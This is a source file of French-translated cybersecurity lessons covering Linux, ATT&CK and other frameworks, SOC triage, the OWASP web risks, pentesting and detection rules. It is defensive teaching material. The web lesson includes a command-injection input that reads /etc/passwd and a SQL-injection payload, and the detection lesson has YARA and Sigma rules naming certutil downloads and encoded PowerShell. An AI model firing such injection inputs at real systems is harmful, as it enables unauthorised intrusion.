// Traduction fr-FR (français de France) des leçons Opérations de
// cybersécurité (37/37, complet : cy-linux …
// secplus-thirdparty-scenarios en ordre de leçons ;
// secplus-netarch-scenarios … secplus-thirdparty-scenarios
// ajoutées le 2026-12-22) — source
// d'auteur uniquement, lue par
// scripts/export-content.mjs. Ne jamais importer depuis le code de
// l'application : les corps premium traduits passent par l'API de
// contenu avec droit d'accès, comme l'anglais. Structure strictement
// parallèle à ../cyber.js — le test de parité
// src/i18n/lessonI18n.test.js le vérifie. Les commandes et le code
// restent en anglais ; les commentaires et libellés sont traduits.

const code = (...lines) => lines.join('\n');

/** @type {Record<string, import('../../schema').LessonContent>} */
export default {
  'cy-linux': {
    overview: [
      "La plupart des serveurs, des outils de sécurité et de l'infrastructure des attaquants tournent sous Linux. Les analystes lisent ses journaux, les testeurs vivent dans son shell, et les deux doivent repérer d'un coup d'œil une permission dangereuse ou un processus suspect.",
      "Cette leçon couvre la navigation et la recherche, les permissions et `chmod`, l'endroit où vivent les comptes et les empreintes de mots de passe, les journaux d'authentification, `sudo` et SUID, les processus et les sockets, les pipelines et base64.",
    ],
    learn: [
      {
        heading: 'Se déplacer et trouver des éléments',
        body: [
          "`pwd` affiche le répertoire courant, `cd` en change et `ls` en liste le contenu. `ls -la` inclut les fichiers cachés, dont le nom commence par un point (comme `.bashrc` ou `.ssh`) — exactement là où la persistance et les secrets ont tendance à se cacher.",
          '`grep` recherche un motif dans du texte : `grep -i "failed" /var/log/auth.log` trouve les échecs de connexion, sans tenir compte de la casse. Le pipe `|` envoie la sortie d\'une commande dans l\'entrée de la suivante, de sorte que de petits outils se combinent en one-liners puissants.',
        ],
      },
      {
        heading: 'Permissions, comptes et privilèges',
        body: [
          "Les permissions sont la lecture (4), l'écriture (2) et l'exécution (1), définies pour le propriétaire, le groupe et tous les autres. `chmod 600 key.pem` donne au propriétaire la lecture et l'écriture et à personne d'autre aucun accès ; SSH refuse d'utiliser une clé privée que d'autres peuvent lire.",
          "`/etc/passwd` liste les comptes mais ne contient plus les empreintes de mots de passe. Les empreintes vivent dans `/etc/shadow`, lisible uniquement par root.",
          "`sudo` exécute une commande en tant qu'un autre utilisateur, root par défaut. Des règles sudo trop larges (par exemple autoriser un éditeur ou un interpréteur en root) sont une voie d'élévation de privilèges : auditez donc sudoers. Un binaire SUID s'exécute avec les privilèges de son propriétaire plutôt que ceux de l'appelant ; les binaires SUID-root sont une cible classique d'escalade, cataloguée sur GTFOBins.",
        ],
      },
      {
        heading: 'Journaux, processus et état du réseau',
        body: [
          "Sous Debian et Ubuntu, les événements d'authentification SSH et sudo vont dans `/var/log/auth.log` ; les systèmes de la famille RHEL utilisent `/var/log/secure`, et les hôtes systemd exposent tout via `journalctl`.",
          "`ps aux` (ou `top` et `htop`) montre les processus en cours d'exécution. Cherchez des parents inhabituels, des noms usurpant des processus système ou une consommation CPU élevée inexpliquée. `ss -tulpn` liste les sockets TCP et UDP en écoute avec le processus propriétaire.",
          "Base64 est un encodage, pas un chiffrement : `base64 -d` l'inverse instantanément. Les attaquants l'utilisent pour faire passer des charges utiles au travers de filtres naïfs ; décodez donc tout ce qui vous semble suspect dans les journaux ou les scripts.",
        ],
      },
    ],
    examples: [
      {
        title: 'Principales sources d\'échecs de connexion SSH',
        code: code(
          'grep "Failed password" /var/log/auth.log \\',
          '  | grep -oE "from [0-9.]+" | cut -d" " -f2 \\',
          '  | sort | uniq -c | sort -nr | head',
        ),
        explanation: "Extrayez l'IP source de chaque échec, comptez les doublons et listez d'abord les sources les plus bruyantes.",
      },
      {
        title: "Vérifications rapides d'élévation de privilèges",
        code: code(
          'sudo -l                                   # que peut lancer cet utilisateur en root ?',
          'find / -perm -4000 -type f 2>/dev/null    # binaires SUID',
          'ls -la ~/.ssh                             # clés et authorized_keys',
          'ss -tulpn                                 # écoutes inattendues',
        ),
        explanation: 'Les défenseurs lancent ces vérifications pour trouver les faiblesses avant les attaquants ; comparez la liste SUID à GTFOBins.',
      },
    ],
    cheatSheet: [
      ['pwd / cd / ls -la', 'Où suis-je / me déplacer / lister, cachés inclus'],
      ['grep -i', 'Rechercher du texte, sans tenir compte de la casse'],
      ['|', 'Envoyer la sortie dans la commande suivante'],
      ['chmod 600', 'Lecture/écriture pour le propriétaire seul (r4 w2 x1)'],
      ['/etc/shadow', 'Empreintes de mots de passe (root seul)'],
      ['/var/log/auth.log', 'Auth SSH/sudo (RHEL : /var/log/secure)'],
      ['sudo', 'Exécuter en tant qu\'un autre utilisateur ; auditer sudoers'],
      ['SUID', 'S\'exécute en tant que propriétaire du fichier ; voir GTFOBins'],
      ['ps aux / ss -tulpn', 'Processus / sockets en écoute'],
      ['base64 -d', 'Décoder : encodage, pas chiffrement'],
    ],
    further_reading: [
      { title: 'Manuel Linux : chmod(1)', url: 'https://man7.org/linux/man-pages/man1/chmod.1.html' },
      { title: 'Manuel Linux : journalctl(1)', url: 'https://man7.org/linux/man-pages/man1/journalctl.1.html' },
      { title: 'Introduction à Linux — The Linux Documentation Project', url: 'https://tldp.org/LDP/intro-linux/html/' },
    ],
  },

  'cy-frameworks': {
    overview: [
      'Les référentiels donnent aux défenseurs une carte commune du déroulement des attaques et de ce qu\'un programme de sécurité doit couvrir. Ils permettent à un SOC de dire « nous n\'avons aucune couverture du mouvement latéral » au lieu de « nous nous sentons exposés ».',
      "Cette leçon couvre les tactiques et techniques de MITRE ATT&CK, la Cyber Kill Chain, le NIST CSF 2.0, le modèle en diamant (Diamond Model), la Pyramide de la douleur (Pyramid of Pain), STIX/TAXII, les équipes violettes (purple teams) et l'OSINT.",
    ],
    learn: [
      {
        heading: 'MITRE ATT&CK',
        body: [
          "ATT&CK est une base de connaissances du comportement réel des adversaires. Les tactiques sont le pourquoi, l'objectif de l'attaquant à chaque étape ; les techniques sont le comment. L'accès initial (Initial Access) consiste à obtenir un premier point d'appui (hameçonnage (phishing), exploitation d'une application exposée, comptes valides). La persistance (Persistence) consiste à rester après un redémarrage (tâches planifiées, clés Run, nouveaux comptes). Le mouvement latéral (Lateral Movement) consiste à se déplacer vers d'autres hôtes (RDP, partages d'administration SMB, pass-the-hash).",
          'Chaque technique a un identifiant, par exemple T1053 (Scheduled Task/Job), qui permet aux outils, aux détections et aux rapports de désigner exactement le même comportement.',
        ],
      },
      {
        heading: 'Kill Chain, CSF et modèle en diamant',
        body: [
          "La Cyber Kill Chain de Lockheed Martin compte sept phases. Briser un seul maillon arrête l'attaque.",
          { stack: {
            title: 'La Cyber Kill Chain',
            items: [
              { badge: '1', name: 'Reconnaissance', does: 'Étudier la cible : personnes, systèmes, services exposés.' },
              { badge: '2', name: 'Armement (Weaponization)', does: 'Associer un exploit à une charge utile, par exemple un document malveillant.' },
              { badge: '3', name: 'Livraison (Delivery)', does: 'Envoyer l\'arme : e-mail d\'hameçonnage, lien malveillant, clé USB abandonnée.' },
              { badge: '4', name: 'Exploitation', does: 'Déclencher la vulnérabilité pour exécuter du code sur la cible.' },
              { badge: '5', name: 'Installation', does: 'Installer un logiciel malveillant (malware) ou une porte dérobée pour la persistance.' },
              { badge: '6', name: 'Commande et contrôle (Command and Control)', does: "Ouvrir un canal pour que l'attaquant pilote l'hôte compromis." },
              { badge: '7', name: 'Actions sur les objectifs (Actions on Objectives)', does: 'Faire ce pour quoi ils sont venus : voler, chiffrer ou détruire des données.' },
            ],
          } },
          'Le NIST CSF 2.0 (2024) organise tout un programme de sécurité en six fonctions.',
          { stack: {
            title: 'Fonctions du NIST CSF 2.0',
            items: [
              { badge: 'GV', name: 'Gouverner (Govern)', tag: 'Nouveau en 2.0', does: "Contexte organisationnel, stratégie de risque, politique et supervision de la chaîne d'approvisionnement ; chapeaute les cinq autres." },
              { badge: 'ID', name: 'Identifier (Identify)', does: "Comprendre les actifs, les risques et le contexte métier." },
              { badge: 'PR', name: 'Protéger (Protect)', does: 'Mesures de protection qui limitent ou contiennent un incident.' },
              { badge: 'DE', name: 'Détecter (Detect)', does: 'Repérer rapidement les événements de cybersécurité.' },
              { badge: 'RS', name: 'Répondre (Respond)', does: 'Agir sur un incident détecté.' },
              { badge: 'RC', name: 'Récupérer (Recover)', does: 'Restaurer les capacités et les services.' },
            ],
          } },
          "Le modèle en diamant relie quatre caractéristiques de chaque intrusion (adversaire, capacité, infrastructure et victime), ce qui aide les analystes à pivoter depuis un élément connu pour découvrir les autres.",
        ],
      },
      {
        heading: 'Pyramide de la douleur et partage de renseignement',
        body: [
          "La Pyramide de la douleur classe les types d'indicateurs selon la douleur infligée aux attaquants quand vous les bloquez. Visez des détections aussi haut que possible.",
          { stack: {
            title: 'La Pyramide de la douleur, du haut vers le bas',
            items: [
              { badge: '6', name: 'TTP', tag: 'Dur', does: 'Tactiques, techniques et procédures. Changer de comportement coûte cher : c\'est ce qui fait le plus mal.' },
              { badge: '5', name: 'Outils (Tools)', tag: 'Exigeant', does: "Force l'attaquant à trouver ou à construire un nouvel outillage." },
              { badge: '4', name: "Artefacts d'hôte et de réseau", tag: 'Agaçant', does: 'Clés de registre, chemins de fichiers, user agents, motifs d\'URI.' },
              { badge: '3', name: 'Noms de domaine', tag: 'Simple', does: 'Peu coûteux à enregistrer, mais demandent un certain effort à remplacer.' },
              { badge: '2', name: 'Adresses IP', tag: 'Facile', does: 'Triviales à faire tourner via des proxies et des hôtes cloud.' },
              { badge: '1', name: "Valeurs d'empreinte", tag: 'Trivial', does: "Changez un octet et l'empreinte change." },
            ],
          } },
          "STIX est un format standard pour décrire le renseignement sur les menaces, et TAXII est le transport pour l'échanger, de sorte que les outils peuvent partager les IoC automatiquement.",
        ],
      },
      {
        heading: 'Équipes violettes et OSINT',
        body: [
          "Une équipe violette, c'est l'équipe rouge et l'équipe bleue qui travaillent ensemble : attaquer, observer si la détection s'est déclenchée, régler, recommencer. Elle améliore la détection bien plus vite qu'un rapport livré des semaines plus tard.",
          "L'OSINT est le renseignement issu de sources publiquement disponibles : moteurs de recherche, réseaux sociaux, enregistrements DNS et journaux de transparence des certificats. Les attaquants l'utilisent pour la reconnaissance ; les défenseurs devraient donc savoir ce qu'il révèle sur eux.",
        ],
      },
    ],
    examples: [
      {
        title: 'Cartographier une mesure dans plusieurs référentiels',
        code: "Besoin : authentification multifacteur pour l'accès distant\n\nNIST CSF 2.0     PR.AA  (Identity Management, Authentication and Access Control)\nISO/IEC 27001    Annexe A 5.17 Informations d'authentification, 8.5 Authentification sécurisée\nCIS Controls v8  6.4 Exiger le MFA pour l'accès réseau distant\nPCI DSS v4.0     8.4.3 MFA pour l'accès réseau distant",
        explanation: "Une mesure bien documentée peut satisfaire plusieurs référentiels à la fois. Une telle cartographie évite aux équipes de construire quatre fois la même mesure pour quatre audits.",
      },
    ],
    cheatSheet: [
      ['Tactique vs technique ATT&CK', 'Objectif (pourquoi) vs méthode (comment)'],
      ['Accès initial (Initial Access)', 'Premier point d\'appui : hameçonnage, applications publiques, comptes valides'],
      ['Persistance (Persistence)', 'Survivre au redémarrage : tâches, clés Run, comptes'],
      ['Mouvement latéral (Lateral Movement)', 'Autres hôtes : RDP, SMB, pass-the-hash'],
      ['Kill Chain', 'Recon → Armement → Livraison → Exploitation → Installation → C2 → Actions'],
      ['NIST CSF 2.0', 'Gouverner, Identifier, Protéger, Détecter, Répondre, Récupérer'],
      ['Modèle en diamant', 'Adversaire, capacité, infrastructure, victime'],
      ['Pyramide de la douleur', 'Empreintes/IP faciles pour les attaquants ; TTP les plus durs'],
      ['STIX / TAXII', 'Format / transport du renseignement'],
      ['Équipe violette', 'Rouge + bleue qui règlent ensemble'],
      ['OSINT', 'Renseignement de sources publiques'],
    ],
    further_reading: [
      { title: 'MITRE ATT&CK', url: 'https://attack.mitre.org/' },
      { title: 'Référentiel de cybersécurité du NIST (NIST Cybersecurity Framework)', url: 'https://www.nist.gov/cyberframework' },
      { title: 'Cyber Kill Chain — Lockheed Martin', url: 'https://www.lockheedmartin.com/en-us/capabilities/cyber/cyber-kill-chain.html' },
    ],
  },

  'cy-soc': {
    overview: [
      "Un centre des opérations de sécurité (security operations center) transforme un flot d'alertes en quelques décisions confiantes. Les analystes qui connaissent les événements de journal clés, savent lire un en-tête d'e-mail et comprennent ce qu'une recherche d'empreinte prouve — et ne prouve pas — sont ceux qui escaladent les bonnes choses.",
      "Cette leçon couvre les niveaux du SOC, les événements Windows Security que chaque analyste mémorise, Sysmon, l'authentification des e-mails, les bacs à sable (sandboxes) et les recherches d'empreintes, la qualité des alertes et la fatigue d'alerte.",
    ],
    learn: [
      {
        heading: 'Comment un SOC est organisé',
        body: [
          "Le niveau 1 trie les alertes : les valider, les enrichir de contexte et escalader les vraies. Le niveau 2 enquête en profondeur ; le niveau 3 chasse et gère les incidents majeurs. Des critères d'escalade clairs maintiennent le niveau 1 rapide et cohérent.",
          "Un vrai positif est une alerte déclenchée par une activité réellement malveillante ; un faux positif s'est déclenché sur une activité bénigne. Suivre les deux taux mesure la qualité de la détection. La fatigue d'alerte — des analystes submergés par le bruit qui manquent de vraies attaques — est le plus grand ennemi du SOC. Réglez les détections, supprimez l'activité connue comme bonne et automatisez l'enrichissement.",
        ],
      },
      {
        heading: 'Événements Windows à connaître par numéro',
        body: [
          "4624 est une ouverture de session réussie et 4625 une ouverture échouée ; le type d'ouverture de session vous dit comment (le type 10 est RemoteInteractive, c'est-à-dire RDP). 4672 signifie que des privilèges spéciaux ont été attribués à une nouvelle ouverture de session, ce qui signale un administrateur. 4720 signifie qu'un compte utilisateur a été créé, et un compte inattendu est un indicateur de persistance. 1102 signifie que le journal d'audit de sécurité a été effacé, un fort indicateur d'anti-forensique.",
          "Sysmon est un outil Microsoft gratuit qui journalise des détails bien plus riches que les réglages par défaut. Son Event ID 1 enregistre la création de processus avec la ligne de commande complète, ce qui est inestimable pour attraper du PowerShell malveillant et l'activité « living off the land ».",
        ],
      },
      {
        heading: "Analyse d'hameçonnage",
        body: [
          "Chaque serveur de messagerie qui traite un message ajoute un en-tête `Received` ; les lire de bas en haut retrace donc le chemin réellement emprunté par le message.",
          "SPF liste les serveurs autorisés à envoyer pour un domaine, DKIM signe le message pour rendre toute altération détectable, et DMARC vérifie que ces résultats s'alignent sur l'adresse From visible et indique aux destinataires quoi faire en cas d'échec (none, quarantine, reject).",
          "Un bac à sable est un environnement isolé où vous exécutez un fichier suspect et observez son comportement : fichiers déposés, clés de registre modifiées, appels réseau effectués. Une recherche d'empreinte sur un service comme VirusTotal vous dit si ce fichier exact est connu comme malveillant, mais changer un seul octet change l'empreinte, donc « aucun résultat » ne prouve pas grand-chose.",
        ],
      },
    ],
    examples: [
      {
        title: "Note d'alerte de niveau 1",
        code: "Alerte :   Voyage impossible - j.smith (Lisbonne 08:02, Singapour 08:40)\nVérifié :  IP de Singapour = nœud de sortie d'un VPN commercial ; aucune invite MFA journalisée\n           L'ordinateur portable de j.smith montre le Wi-Fi du bureau de Lisbonne à 08:40\nVerdict :  Probable vol de jeton (réutilisation de session sans MFA)\nAction :   Sessions révoquées, mot de passe réinitialisé, escaladé au niveau 2 (P2)\nTicket :   INC-48213",
        explanation: "Une bonne note consigne ce qui a été vérifié, le verdict et l'action, pour que l'analyste suivant puisse continuer sans refaire le travail.",
      },
    ],
    cheatSheet: [
      ['Niveau 1 / 2 / 3', 'Trier / enquêter / chasser et incidents majeurs'],
      ['4624 / 4625', 'Ouverture de session réussie / échouée (type 10 = RDP)'],
      ['4672', 'Privilèges spéciaux attribués'],
      ['4720', 'Compte utilisateur créé'],
      ['1102', 'Journal de sécurité effacé'],
      ['Sysmon ID 1', 'Création de processus avec ligne de commande'],
      ['En-têtes Received', 'À lire de bas en haut'],
      ['SPF / DKIM / DMARC', 'Expéditeurs autorisés / signature / alignement + politique'],
      ['Bac à sable', 'Exécuter en sécurité, observer le comportement'],
      ["Recherche d'empreinte", "Fichier exact connu comme mauvais ; l'absence ne prouve pas grand-chose"],
      ["Fatigue d'alerte", 'Régler, supprimer le connu-bon, automatiser'],
    ],
    further_reading: [
      { title: 'NIST SP 800-61 Rev. 2 : Guide de traitement des incidents de sécurité informatique', url: 'https://csrc.nist.gov/pubs/sp/800/61/r2/final' },
      { title: 'ID d\'événements de sécurité Windows à surveiller — Microsoft Learn', url: 'https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/appendix-l--events-to-monitor' },
      { title: 'SANS Internet Storm Center', url: 'https://isc.sans.edu/' },
    ],
  },

  'cy-web': {
    overview: [
      "Les applications web sont la porte d'entrée de la plupart des organisations et la voie d'accès la plus courante pour les attaquants. L'OWASP Top 10 est la référence commune de ce qui tourne mal, et l'essentiel se résume à faire confiance aux entrées ou à sauter une vérification d'autorisation.",
      "Cette leçon couvre le contrôle d'accès défaillant et l'IDOR, la SSRF, la traversée de chemin (path traversal), le XSS et les drapeaux de cookie, les pièges des JWT, l'injection de commandes, la mauvaise configuration, la désérialisation non sécurisée, la CSP et les outils utilisés pour les tester.",
    ],
    learn: [
      {
        heading: "Contrôle d'accès et IDOR",
        body: [
          "Le contrôle d'accès défaillant (Broken Access Control) est le numéro un de l'OWASP Top 10 (2021). L'exemple classique est l'IDOR (Insecure Direct Object Reference) : changer `/account?id=123` en `124` affiche le compte de quelqu'un d'autre parce que le serveur n'a jamais vérifié la propriété. Appliquez l'autorisation côté serveur à chaque requête, pour chaque objet.",
        ],
      },
      {
        heading: 'Faire faire des choses au serveur : SSRF, traversée, injection de commandes',
        body: [
          "La SSRF (server-side request forgery) fait envoyer au serveur des requêtes vers des cibles internes ou non prévues. Dans le cloud, le prix est le service de métadonnées d'instance à l'adresse `169.254.169.254`, qui peut distribuer des identifiants IAM. IMDSv2 sur AWS exige un jeton de session obtenu par une requête PUT, ce qui bloque la plupart des SSRF.",
          "La traversée de chemin utilise des séquences `../` (souvent encodées en URL) pour lire des fichiers hors du dossier prévu. Canonicalisez les chemins et vérifiez-les par rapport à une liste d'autorisation. L'injection de commandes fait exécuter au serveur des commandes du système d'exploitation via une entrée, par exemple un formulaire ping acceptant `8.8.8.8; cat /etc/passwd`.",
        ],
      },
      {
        heading: 'Attaquer les autres utilisateurs : XSS et sessions',
        body: [
          "Le XSS stocké enregistre un script malveillant sur le serveur pour qu'il s'exécute pour chaque visiteur ; le XSS réfléchi rebondit sur une seule requête ; le XSS DOM vit entièrement dans le JavaScript côté client. Une Content Security Policy restreint les sources depuis lesquelles une page peut charger des scripts, une solide couche de défense en profondeur.",
          "Les drapeaux de cookie comptent : HttpOnly empêche JavaScript de lire le cookie, Secure ne l'envoie qu'en HTTPS, et SameSite limite son envoi sur les requêtes cross-site. Avec les JWT, testez si le serveur accepte `alg: none` ou utilise une clé de signature faible et devinable. Vérifiez toujours les signatures avec un algorithme fixe et attendu.",
        ],
      },
      {
        heading: 'Mauvaise configuration, désérialisation et outillage',
        body: [
          "La mauvaise configuration de sécurité (Security Misconfiguration) couvre les réglages par défaut non sécurisés, les messages d'erreur verbeux, le stockage ouvert et les fonctionnalités inutiles ; durcissez avec des références de base (baselines) et une analyse de configuration automatisée. La désérialisation non sécurisée, transformer des données sérialisées non fiables en objets, peut mener à l'exécution de code ; la liste 2021 la regroupe sous Software and Data Integrity Failures.",
          "Burp Suite (l'édition Community est gratuite) est le proxy d'interception standard pour les tests web ; OWASP ZAP est une alternative entièrement gratuite. Ne vous entraînez que sur des labos et des applications que vous êtes autorisé à tester.",
        ],
      },
    ],
    examples: [
      {
        title: "Injection SQL et le correctif",
        code: "# Vulnérable : l'entrée est collée dans le texte de la requête\nq = \"SELECT * FROM users WHERE name = '\" + name + \"'\"\n# name = \"' OR '1'='1\"  ->  renvoie tous les utilisateurs\n\n# Corrigé : requête paramétrée ; l'entrée n'est jamais que des données\ncur.execute(\"SELECT * FROM users WHERE name = %s\", (name,))",
        explanation: "L'échappement et les listes de blocage sont fragiles. Les requêtes paramétrées séparent le code des données, de sorte qu'aucune entrée ne peut changer la structure de la requête.",
      },
    ],
    cheatSheet: [
      ['OWASP n° 1 (2021)', "Contrôle d'accès défaillant"],
      ['IDOR', "Changer un ID, voir les données d'autrui"],
      ['SSRF', "Le serveur récupère des URL choisies par l'attaquant ; 169.254.169.254"],
      ['IMDSv2', 'Jeton de session (PUT) qui bloque la plupart des SSRF'],
      ['Traversée de chemin', '../ (encodé) sort du dossier'],
      ['XSS stocké / réfléchi / DOM', 'Enregistré / par requête / JS côté client'],
      ['HttpOnly / Secure / SameSite', 'Pas d\'accès JS / HTTPS seul / limites cross-site'],
      ['Pièges JWT', 'alg none, clé de signature faible'],
      ['Injection de commandes', "L'entrée exécute des commandes du système"],
      ['CSP', 'Restreindre les sources de scripts ; défense en profondeur contre le XSS'],
      ['Burp Suite / ZAP', "Proxies d'interception"],
    ],
    further_reading: [
      { title: 'OWASP Top 10', url: 'https://owasp.org/www-project-top-ten/' },
      { title: 'Série de fiches de synthèse OWASP (Cheat Sheet Series)', url: 'https://cheatsheetseries.owasp.org/' },
      { title: 'PortSwigger Web Security Academy', url: 'https://portswigger.net/web-security' },
    ],
  },

  'cy-pentest': {
    overview: [
      "Un test d'intrusion (penetration test) est une simulation autorisée et cadrée d'une vraie attaque, qui se termine par un rapport aidant l'organisation à corriger ce qui a été trouvé. La méthode compte autant que les exploits : sans autorisation, c'est un crime, et sans rapport clair, c'est de l'argent gaspillé.",
      "Cette leçon couvre les règles d'engagement et les types de test, la reconnaissance et le scan nmap, l'exploitation avec Metasploit, l'élévation de privilèges, les attaques d'identifiants Windows, le cassage, le pivot et le rapport.",
    ],
    learn: [
      {
        heading: 'Avant le premier paquet',
        body: [
          "Une autorisation écrite et un périmètre convenu, les règles d'engagement, doivent exister avant tout test : ce qui est dans le périmètre, ce qui est hors limites, les fenêtres de test et les contacts d'urgence. Sans eux, tester peut être un crime.",
          "Dans un test en boîte noire, le testeur n'a aucune connaissance préalable de la cible ; boîte blanche signifie une connaissance complète (architecture, code source) ; boîte grise signifie une connaissance partielle, par exemple un compte utilisateur normal.",
        ],
      },
      {
        heading: 'Reconnaissance et scan',
        body: [
          "La reconnaissance passive recueille des informations sans toucher la cible : WHOIS, OSINT, transparence des certificats. La reconnaissance active interagit directement, comme le fait le scan de ports.",
          "`nmap -sS` lance un scan TCP SYN (« half-open ») : il envoie SYN, lit SYN-ACK (ouvert) ou RST (fermé) et ne termine jamais la poignée de main. `-sV` ajoute la détection de service et de version, `-O` détecte le système d'exploitation, et `-A` active ensemble la détection d'OS, la détection de version, les scripts et le traceroute.",
        ],
      },
      {
        heading: 'Exploitation et escalade',
        body: [
          "Metasploit est un référentiel d'exploitation composé de modules et de charges utiles pilotés depuis `msfconsole` ; Meterpreter est sa charge utile avancée en mémoire. L'élévation de privilèges obtient des permissions supérieures à celles de départ : verticale, d'utilisateur à administrateur ; horizontale, d'un utilisateur à un autre.",
          "Le pass-the-hash s'authentifie avec une empreinte NTLM au lieu du mot de passe ; atténuez-le avec LAPS, Credential Guard et un modèle d'administration en niveaux. Le Kerberoasting demande des tickets de service pour des comptes dotés de SPN et les casse hors ligne ; des mots de passe de comptes de service longs et aléatoires ou des comptes de service gérés de groupe (gMSA) le défont. Hashcat (ou John the Ripper) casse les empreintes hors ligne avec l'accélération GPU, et des empreintes fortes et lentes y résistent.",
          "Le pivot utilise un hôte compromis pour atteindre des réseaux qui n'étaient pas directement accessibles, via des tunnels SSH, des proxies SOCKS ou des outils comme chisel.",
        ],
      },
      {
        heading: 'Rapport',
        body: [
          "Le rapport commence par une synthèse pour la direction en termes métier (ce qu'un attaquant pourrait accomplir et avec quelle urgence agir), suivie des constats avec leur gravité, leurs preuves et des étapes de remédiation précises. Le rapport est le produit pour lequel le client paie réellement.",
        ],
      },
    ],
    examples: [
      {
        title: "Un premier scan typique d'une cible autorisée",
        code: code(
          'nmap -sS -p- --min-rate 1000 -oA full 10.10.10.5   # tous les ports TCP, half-open',
          'nmap -sV -sC -p 22,80,445 -oA services 10.10.10.5  # versions + scripts par défaut',
        ),
        explanation: "Trouvez d'abord tous les ports ouverts, puis ne prenez l'empreinte que de ceux-là. `-oA` enregistre les résultats dans tous les formats pour le rapport.",
      },
    ],
    cheatSheet: [
      ["Règles d'engagement", "Autorisation écrite + périmètre d'abord"],
      ['Boîte noire / grise / blanche', 'Aucune / partielle / complète connaissance'],
      ['Recon passive vs active', 'OSINT, WHOIS vs scan'],
      ['nmap -sS', 'Scan SYN half-open'],
      ['-sV / -O / -A', 'Versions / OS / tout'],
      ['Metasploit', "Référentiel d'exploitation ; charge utile Meterpreter"],
      ['Escalade verticale vs horizontale', 'Utilisateur → administrateur vs utilisateur → utilisateur'],
      ['Pass-the-hash', 'Empreinte NTLM comme identifiant ; LAPS, Credential Guard'],
      ['Kerberoasting', 'Casser les tickets de service SPN ; gMSA'],
      ['Hashcat / John', 'Cassage GPU hors ligne'],
      ['Pivot', 'Tunnel via un hôte compromis'],
      ['Première page du rapport', 'Synthèse pour la direction en termes métier'],
    ],
    further_reading: [
      { title: "NIST SP 800-115 : Guide technique des tests et de l'évaluation de la sécurité de l'information", url: 'https://csrc.nist.gov/pubs/sp/800/115/final' },
      { title: 'OWASP Web Security Testing Guide', url: 'https://owasp.org/www-project-web-security-testing-guide/' },
      { title: 'Documentation Kali Linux', url: 'https://www.kali.org/docs/' },
    ],
  },

  'cy-detection': {
    overview: [
      "L'ingénierie de la détection, c'est écrire, tester et maintenir les règles qui transforment les journaux en alertes. Bien faite, c'est l'ingénierie logicielle appliquée au SOC : versionnée, testée et mesurée par rapport aux vraies techniques des attaquants.",
      "Cette leçon couvre les règles Sigma, YARA et Snort/Suricata, la détection par signature versus par anomalie, la couverture ATT&CK, la détection comme code, les comportements à forte valeur à détecter et la validation que les détections se déclenchent.",
    ],
    learn: [
      {
        heading: 'Langages de règles',
        body: [
          "Sigma est un format générique, agnostique du SIEM, pour les détections dans les journaux : écrivez la logique une fois en YAML, puis convertissez-la en requêtes Splunk, Elastic ou Microsoft Sentinel. Les règles YARA identifient les fichiers de logiciels malveillants avec des chaînes et des conditions, et sont utilisées par les scanners et les bacs à sable. Snort et Suricata sont des moteurs IDS/IPS réseau open source qui font correspondre des règles de signature au trafic.",
          "La détection par signature fait correspondre des motifs connus comme mauvais : précise, mais aveugle aux attaques nouvelles. La détection par anomalie signale les écarts par rapport à une référence de base : elle attrape la nouveauté, mais elle est plus bruyante.",
        ],
      },
      {
        heading: 'Couverture et discipline',
        body: [
          "Cartographier chaque détection sur les techniques ATT&CK montre où vous avez une couverture et où vous êtes aveugle ; une carte thermique des techniques rend les trous évidents. La détection comme code stocke les règles dans git, les teste, les relit comme du code et les déploie via la CI.",
          "Validez qu'une détection fonctionne en émulant la technique en sécurité, par exemple avec Atomic Red Team, et en confirmant que l'alerte se déclenche. Faites-le d'abord dans un labo ou un environnement contrôlé.",
        ],
      },
      {
        heading: 'Comportements qui valent la peine d\'être détectés',
        body: [
          "L'abus de PowerShell montre souvent des commandes encodées (`-enc`) et des download cradles ; activez Script Block Logging (Event ID 4104) pour voir le script décodé. « Living off the land » signifie abuser d'outils intégrés comme `certutil` ou `rundll32` (LOLBins). Ils sont difficiles à bloquer : détectez donc les paires de processus parent/enfant et les arguments inhabituels.",
          "Le beaconing, c'est un logiciel malveillant qui rappelle son C2 à intervalles réguliers, détectable par une régularité de timing et de taille de requêtes. Le tunnelling DNS cache des données ou du C2 dans des requêtes DNS ; cherchez des sous-domaines longs à forte entropie et des volumes de requêtes inhabituellement élevés vers un seul domaine.",
        ],
      },
    ],
    examples: [
      {
        title: 'Une règle Sigma pour PowerShell encodé',
        code: code(
          'title: Ligne de commande PowerShell encodée',
          'logsource:',
          '  category: process_creation',
          '  product: windows',
          'detection:',
          '  selection:',
          '    Image|endswith: \\powershell.exe',
          '    CommandLine|contains:',
          '      - " -enc "',
          '      - " -EncodedCommand "',
          '  condition: selection',
          'level: medium',
          'tags:',
          '  - attack.execution',
          '  - attack.t1059.001',
        ),
        explanation: "Écrite une fois, convertie avec la CLI Sigma dans le langage de requête du SIEM que vous exploitez, et étiquetée vers ATT&CK pour la cartographie de couverture.",
      },
      {
        title: 'Une règle YARA minimale',
        code: code(
          'rule Suspicious_Downloader {',
          '  strings:',
          '    $a = "certutil -urlcache -split -f" nocase',
          '    $b = "FromBase64String" nocase',
          '  condition:',
          '    any of them',
          '}',
        ),
        explanation: 'Des chaînes plus une condition ; les vraies règles ajoutent des chaînes plus précises et des vérifications de type de fichier pour éviter les faux positifs.',
      },
    ],
    cheatSheet: [
      ['Sigma', 'Règles de journaux agnostiques du SIEM (YAML)'],
      ['YARA', 'Règles de motifs pour fichiers malveillants'],
      ['Snort / Suricata', 'Signatures IDS/IPS réseau'],
      ['Signature vs anomalie', 'Connu-mauvais (précise) vs écart (plus bruyante)'],
      ['Cartographie ATT&CK', 'Mesurer la couverture, trouver les trous'],
      ['Détection comme code', 'Git, tests, relecture, CI'],
      ['Événement 4104', 'PowerShell Script Block Logging'],
      ['LOLBins', 'certutil, rundll32 : surveiller parents et arguments'],
      ['Beaconing', 'Rappels C2 réguliers : timing et taille'],
      ['Tunnelling DNS', 'Sous-domaines longs à forte entropie'],
      ['Atomic Red Team', 'Émuler une technique pour tester une détection'],
    ],
    further_reading: [
      { title: 'Sigma — Format de signature générique pour les systèmes SIEM', url: 'https://github.com/SigmaHQ/sigma' },
      { title: 'Règles de détection Elastic', url: 'https://github.com/elastic/detection-rules' },
      { title: 'MITRE ATT&CK — Techniques Enterprise', url: 'https://attack.mitre.org/techniques/enterprise/' },
    ],
  },

  'cy-ir-forensics': {
    overview: [
      "Quand la prévention échoue, la qualité de la réponse décide de l'ampleur des dégâts. Une bonne réponse aux incidents arrête la propagation, préserve les preuves nécessaires pour comprendre ce qui s'est passé et communique sans mettre la puce à l'oreille de l'attaquant.",
